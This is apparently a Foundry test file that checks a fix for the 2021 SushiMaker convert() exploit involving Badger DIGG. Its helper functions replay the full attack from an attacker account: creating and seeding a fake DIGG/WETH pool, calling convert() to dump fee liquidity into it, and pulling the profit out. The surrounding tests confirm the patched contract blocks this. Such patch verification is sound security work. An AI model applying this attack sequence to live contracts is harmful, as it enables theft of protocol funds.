// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the SushiMaker bridgeless convert() exploit (Badger DIGG, Jan 2021).
//
// The fix (patch/fix.diff): bridgeFor() reverts with "SushiMaker: No bridge set" when a token
// has no bridge, instead of silently returning WETH. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/contracts/SushiMaker.sol)
// compiled with the on-chain contract's exact compiler settings, immutables carried over; it is
// built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// The attack is the one the Playground replays (the registry test's own testHack declares
// convert() as `view` and cannot run it): every step is a plain call from the attacker EOA, with
// tx.origin == msg.sender so SushiMaker's onlyEOA check passes.
//
// Run offline: _shared/run_poc.sh 2021-01-Sushi_Badger_Digg_exp --match-path test/Sushi_Badger_Digg_patch.sol -vv

interface IPatchWETH {
    function deposit() external payable;
    function approve(address spender, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
}

interface IPatchERC20 {
    function approve(address spender, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
}

interface IPatchRouter {
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory amounts);
    function addLiquidity(
        address tokenA,
        address tokenB,
        uint256 amountADesired,
        uint256 amountBDesired,
        uint256 amountAMin,
        uint256 amountBMin,
        address to,
        uint256 deadline
    ) external returns (uint256 amountA, uint256 amountB, uint256 liquidity);
    function removeLiquidity(
        address tokenA,
        address tokenB,
        uint256 liquidity,
        uint256 amountAMin,
        uint256 amountBMin,
        address to,
        uint256 deadline
    ) external returns (uint256 amountA, uint256 amountB);
}

interface IPatchFactory {
    function createPair(address tokenA, address tokenB) external returns (address pair);
    function getPair(address tokenA, address tokenB) external view returns (address pair);
}

interface IPatchPair {
    function approve(address spender, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
    function getReserves() external view returns (uint112, uint112, uint32);
}

interface IPatchSushiMaker {
    function convert(address token0, address token1) external; // state-changing, not view
    function bridgeFor(address token) external view returns (address);
    function setBridge(address token, address bridge) external;
    function owner() external view returns (address);
}

contract SushiBadgerDiggPatchTest is Test {
    address constant ATTACKER = 0x3EcEf08D0e2DaD803847E052249bb4F8bFf2D5bB; // funded EOA in the dump
    IPatchWETH constant WETH = IPatchWETH(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
    address constant WBTC = 0x2260FAC5E5542a773Aa44fBCfeDf7C193bc2C599;
    address constant DIGG = 0x798D1bE841a82a273720CE31c822C61a67a601C3;
    address constant SUSHI = 0x6B3595068778DD592e39A122f4f5a5cF09C90fE2;
    address constant BAR = 0x8798249c2E607446EfB7Ad49eC89dD1865Ff4272;
    IPatchRouter constant ROUTER = IPatchRouter(0xd9e1cE17f2641f24aE83637ab66a2cca9C378B9F);
    IPatchFactory constant FACTORY = IPatchFactory(0xC0AEe478e3658e2610c5F7A4A2E1777cE9e4f2Ac);
    IPatchSushiMaker constant MAKER = IPatchSushiMaker(0xE11fc0B43ab98Eb91e9836129d1ee7c3Bc95df50);
    address constant WBTC_WETH_PAIR = 0xCEfF51756c56CeFFCA006cD410B03FFC46dd3a58;
    address constant WETH_SUSHI_PAIR = 0x795065dCc9f64b5614C407a6EFDC400DA6221FB0;
    IPatchPair constant FEE_PAIR = IPatchPair(0x9a13867048e01c663ce8Ce2fE0cDAE69Ff9F35E3); // WBTC/DIGG

    string constant PATCHED_RUNTIME = "patch/runtime/0xe11fc0b43ab98eb91e9836129d1ee7c3bc95df50.hex";
    uint256 constant SEED = 0.001 ether;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 11_720_049);
        _completeForkState();
        vm.label(address(MAKER), "SushiMaker");
        vm.label(ATTACKER, "Attacker EOA");
        vm.deal(ATTACKER, 1 ether);
    }

    /// anvil_state.json was captured from the registry testHack, which stops at convert() (see the
    /// write-up), so it lacks the state convert() reads after that point: the pairs' factory /
    /// totalSupply / kLast slots, two factory getPair entries, one WETH balance, and the SUSHI token
    /// and WETH/SUSHI pair. These are the same block-11,720,049 values the EVM Playground bundle
    /// (public/poc-data/2021-01-Sushi_Badger_Digg.json) runs with; the two missing contracts' code
    /// is copied from it into patch/fork-state/. Nothing here touches the SushiMaker.
    function _completeForkState() internal {
        _st(address(WETH), 0x20db7a6b0cae05dc43c7588d71a84c7675222d2a6ca56a16f22ea9ae044b0146, 0x000000000000000000000000000000000000000000000002ee709c81362308c7);
        _st(address(FEE_PAIR), 0x0000000000000000000000000000000000000000000000000000000000000005, 0x000000000000000000000000c0aee478e3658e2610c5f7a4a2e1777ce9e4f2ac);
        _st(address(FEE_PAIR), 0x000000000000000000000000000000000000000000000000000000000000000b, 0x00000000000000000000000000000000000000000000008036f36bbbba5dc10a);
        _st(address(FEE_PAIR), 0x0000000000000000000000000000000000000000000000000000000000000000, 0x000000000000000000000000000000000000000000000000000000013b165fda);
        _st(WBTC_WETH_PAIR, 0x0000000000000000000000000000000000000000000000000000000000000005, 0x000000000000000000000000c0aee478e3658e2610c5f7a4a2e1777ce9e4f2ac);
        _st(WBTC_WETH_PAIR, 0x000000000000000000000000000000000000000000000000000000000000000b, 0x00000000000000000000000000000000001de2d12fab49eff62fa7b173264db4);
        _st(address(FACTORY), 0x8dece6de69b9464760f29f62121bcc2fc9015b7aa41405c25da14f7ba4074e9d, 0x000000000000000000000000ceff51756c56ceffca006cd410b03ffc46dd3a58);
        _st(address(FACTORY), 0x0d22f9bb55f9d7b6aa249d812e0c2d66afc1044693348bf14a9c40fd8602bc4b, 0x000000000000000000000000ceff51756c56ceffca006cd410b03ffc46dd3a58);
        _st(address(FACTORY), 0x238c2393069bc26b661b2b9498cabf93cfacae78ad104c17878cdcb8df099b17, 0x000000000000000000000000795065dcc9f64b5614c407a6efdc400da6221fb0);
        _st(address(FACTORY), 0x630e4d66aebf7b2d91d8536c62fd69bf4e3c2c63c07cfd7d3935811227dce351, 0x000000000000000000000000795065dcc9f64b5614c407a6efdc400da6221fb0);
        // UniswapV2Factory.getPair (slot 3) holds every pair under both token orders. Neither
        // recording read the (DIGG, WBTC) order, so it is missing from both states; only the
        // functionality test (DIGG swapped to its WBTC bridge) needs it.
        vm.store(
            address(FACTORY),
            keccak256(abi.encode(WBTC, keccak256(abi.encode(DIGG, uint256(3))))),
            bytes32(uint256(uint160(address(FEE_PAIR))))
        );
        vm.etch(SUSHI, vm.parseBytes(vm.trim(vm.readFile("patch/fork-state/0x6b3595068778dd592e39a122f4f5a5cf09c90fe2.hex"))));
        _st(SUSHI, 0xa60c07f2aed92cf0e2ca94448542cb8f5cc91bf932d411877ec1850bf66a155f, 0x00000000000000000000000000000000000000000000797a122958c6faf71ebf);
        vm.etch(WETH_SUSHI_PAIR, vm.parseBytes(vm.trim(vm.readFile("patch/fork-state/0x795065dcc9f64b5614c407a6efdc400da6221fb0.hex"))));
        _st(WETH_SUSHI_PAIR, 0x0000000000000000000000000000000000000000000000000000000000000005, 0x000000000000000000000000c0aee478e3658e2610c5f7a4a2e1777ce9e4f2ac);
        _st(WETH_SUSHI_PAIR, 0x0000000000000000000000000000000000000000000000000000000000000006, 0x0000000000000000000000006b3595068778dd592e39a122f4f5a5cf09c90fe2);
        _st(WETH_SUSHI_PAIR, 0x0000000000000000000000000000000000000000000000000000000000000007, 0x000000000000000000000000c02aaa39b223fe8d0a0e5c4f27ead9083c756cc2);
        _st(WETH_SUSHI_PAIR, 0x0000000000000000000000000000000000000000000000000000000000000008, 0x6a472273000000000002ee709c81362308c700000000797a122958c6faf71ebf);
        _st(WETH_SUSHI_PAIR, 0x000000000000000000000000000000000000000000000000000000000000000b, 0x0000000000000000000000000001641910e0c77282ec383a97e18d094d2bde79);
        _st(WETH_SUSHI_PAIR, 0x000000000000000000000000000000000000000000000000000000000000000c, 0x0000000000000000000000000000000000000000000000000000000000000001);
    }

    function _st(address account, uint256 slot, uint256 value) internal {
        vm.store(account, bytes32(slot), bytes32(value));
    }

    function _applyPatch() internal {
        vm.etch(address(MAKER), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// The owner sets bridges with the real setBridge(). The reconstructed fork state does not
    /// carry SushiMaker's owner slot (owner() is 0), so a test owner is written into slot 0
    /// (BoringOwnable.owner).
    function _setBridges(bool includeDigg) internal {
        address ownerAddr = makeAddr("sushiOps");
        vm.store(address(MAKER), bytes32(uint256(0)), bytes32(uint256(uint160(ownerAddr))));
        assertEq(MAKER.owner(), ownerAddr);
        vm.startPrank(ownerAddr);
        MAKER.setBridge(WBTC, address(WETH)); // WBTC is swapped on the deep WBTC/WETH pair, explicitly
        if (includeDigg) MAKER.setBridge(DIGG, WBTC); // what Sushi set by hand after the incident
        vm.stopPrank();
    }

    /// Setup steps of the attack, from the attacker EOA: 0.001 ETH -> WETH, half of it
    /// WETH -> WBTC -> DIGG, then createPair(DIGG, WETH) and seed it with the rest.
    function _prepareFakePair() internal returns (IPatchPair fakePair) {
        vm.startPrank(ATTACKER, ATTACKER);
        WETH.deposit{value: SEED}();
        WETH.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](3);
        path[0] = address(WETH);
        path[1] = WBTC;
        path[2] = DIGG;
        ROUTER.swapExactTokensForTokens(SEED / 2, 0, path, ATTACKER, type(uint256).max);
        fakePair = IPatchPair(FACTORY.createPair(DIGG, address(WETH)));
        IPatchERC20(DIGG).approve(address(ROUTER), type(uint256).max);
        ROUTER.addLiquidity(
            address(WETH), DIGG, SEED / 2, IPatchERC20(DIGG).balanceOf(ATTACKER), 0, 0, ATTACKER, type(uint256).max
        );
        vm.stopPrank();
        assertEq(FACTORY.getPair(DIGG, address(WETH)), address(fakePair), "attacker pool is getPair(DIGG, WETH)");
    }

    /// Profit steps: pull the attacker's liquidity out and sell the DIGG back to WETH.
    function _rugPull(IPatchPair fakePair) internal {
        vm.startPrank(ATTACKER, ATTACKER);
        fakePair.approve(address(ROUTER), type(uint256).max);
        ROUTER.removeLiquidity(
            address(WETH), DIGG, fakePair.balanceOf(ATTACKER), 0, 0, ATTACKER, type(uint256).max
        );
        address[] memory path = new address[](3);
        path[0] = DIGG;
        path[1] = WBTC;
        path[2] = address(WETH);
        ROUTER.swapExactTokensForTokens(IPatchERC20(DIGG).balanceOf(ATTACKER), 0, path, ATTACKER, type(uint256).max);
        vm.stopPrank();
    }

    /// Control: the original SushiMaker sells its DIGG into the attacker's pool.
    function test_vulnerable_feeLpDrainedIntoAttackerPool() public {
        uint256 wethBefore = WETH.balanceOf(ATTACKER);
        uint256 makerLp = FEE_PAIR.balanceOf(address(MAKER));
        IPatchPair fakePair = _prepareFakePair();

        vm.prank(ATTACKER, ATTACKER);
        MAKER.convert(WBTC, DIGG);
        assertEq(FEE_PAIR.balanceOf(address(MAKER)), 0, "fee LP burned");

        _rugPull(fakePair);
        uint256 profit = WETH.balanceOf(ATTACKER) - wethBefore;
        emit log_named_uint("vulnerable: SushiMaker WBTC/DIGG LP burned", makerLp);
        emit log_named_decimal_uint("vulnerable: attacker WETH gained", profit, 18);
        assertGt(profit, 500 ether, "vulnerable SushiMaker should be drained");
    }

    /// The patched SushiMaker: the same attack reverts in bridgeFor(); the fee LP stays put and
    /// the attacker only gets its own seed back.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 wethBefore = WETH.balanceOf(ATTACKER);
        uint256 makerLp = FEE_PAIR.balanceOf(address(MAKER));
        IPatchPair fakePair = _prepareFakePair();
        (uint112 r0Before, uint112 r1Before,) = fakePair.getReserves();

        vm.prank(ATTACKER, ATTACKER);
        vm.expectRevert(bytes("SushiMaker: No bridge set"));
        MAKER.convert(WBTC, DIGG);

        assertEq(FEE_PAIR.balanceOf(address(MAKER)), makerLp, "fee LP stays with the SushiMaker");
        (uint112 r0After, uint112 r1After,) = fakePair.getReserves();
        assertEq(r0After, r0Before, "nothing sold into the attacker pool");
        assertEq(r1After, r1Before, "nothing sold into the attacker pool");

        _rugPull(fakePair);
        uint256 got = WETH.balanceOf(ATTACKER) - wethBefore;
        emit log_named_uint("patched: SushiMaker WBTC/DIGG LP kept", FEE_PAIR.balanceOf(address(MAKER)));
        emit log_named_decimal_uint("patched: attacker WETH at the end (seed was 0.001)", got, 18);
        assertLe(got, SEED, "attacker gets at most its own seed back");
    }

    /// The check is about any unconfigured token, not just the first one looked up: with WBTC
    /// configured but DIGG forgotten (the Onsen listing mistake), the attack still reverts.
    function test_patched_missingDiggBridgeStillReverts() public {
        _applyPatch();
        _setBridges(false);
        uint256 makerLp = FEE_PAIR.balanceOf(address(MAKER));
        _prepareFakePair();

        assertEq(MAKER.bridgeFor(WBTC), address(WETH));
        vm.expectRevert(bytes("SushiMaker: No bridge set"));
        MAKER.bridgeFor(DIGG);

        vm.prank(ATTACKER, ATTACKER);
        vm.expectRevert(bytes("SushiMaker: No bridge set"));
        MAKER.convert(WBTC, DIGG);
        assertEq(FEE_PAIR.balanceOf(address(MAKER)), makerLp, "fee LP stays with the SushiMaker");
    }

    /// The patch keeps the SushiMaker working: with bridges set by the owner, convert(WBTC, DIGG)
    /// burns the fee LP, swaps DIGG -> WBTC -> WETH -> SUSHI on real pools and pays the SushiBar,
    /// even while the attacker's DIGG/WETH pool exists.
    function test_patched_configuredBridgesConvertToSushi() public {
        _applyPatch();
        _setBridges(true);
        IPatchPair fakePair = _prepareFakePair();
        (uint112 r0Before, uint112 r1Before,) = fakePair.getReserves();
        uint256 barSushiBefore = IPatchERC20(SUSHI).balanceOf(BAR);

        address keeper = makeAddr("keeper");
        vm.prank(keeper, keeper);
        MAKER.convert(WBTC, DIGG);

        uint256 sushiToBar = IPatchERC20(SUSHI).balanceOf(BAR) - barSushiBefore;
        emit log_named_decimal_uint("patched: SUSHI sent to the SushiBar", sushiToBar, 18);
        assertEq(FEE_PAIR.balanceOf(address(MAKER)), 0, "fee LP converted");
        assertGt(sushiToBar, 0, "xSUSHI stakers receive SUSHI");
        (uint112 r0After, uint112 r1After,) = fakePair.getReserves();
        assertEq(r0After, r0Before, "attacker pool not used");
        assertEq(r1After, r1Before, "attacker pool not used");
    }
}
